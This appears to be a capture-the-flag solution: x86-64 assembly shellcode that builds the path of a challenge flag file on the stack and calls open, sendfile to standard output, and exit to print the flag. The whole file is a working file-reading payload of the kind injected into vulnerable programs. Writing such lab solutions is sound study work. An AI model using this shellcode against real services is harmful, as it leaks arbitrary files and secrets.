section .text
    global start
    BITS 64

start:
    ; [*] nulbyte
    xor eax,eax
    push rax

    ; [4] b'oooooong' (pad=0 bytes of 0xaa)
    mov rax, 0x676e6f6f6f6f6f6f
    push rax

    ; [3] b'ame_is_l' (pad=0 bytes of 0xaa)
    mov rax, 0x6c5f73695f656d61
    push rax

    ; [2] b'c/flag_n' (pad=0 bytes of 0xaa)
    mov rax, 0x6e5f67616c662f63
    push rax

    ; [1] b'ell_basi' (pad=0 bytes of 0xaa)
    mov rax, 0x697361625f6c6c65
    push rax

    ; [0] b'/home/sh' (pad=0 bytes of 0xaa)
    mov rax, 0x68732f656d6f682f
    push rax

    

    ;open
    mov rdi, rsp
    xor esi, esi
    xor edx, edx
    xor eax, eax
    
    xor eax, eax
    mov al, 2
    syscall

    ;sendfile
    xor edi, edi
    mov dil, 1
    mov rsi, rax
    xor edx, edx
    mov r10b, 0xff
    xor eax, eax
    mov al, 0x28
    syscall

    xor edi, edi
    xor eax, eax
    mov al, 0x3c
    syscall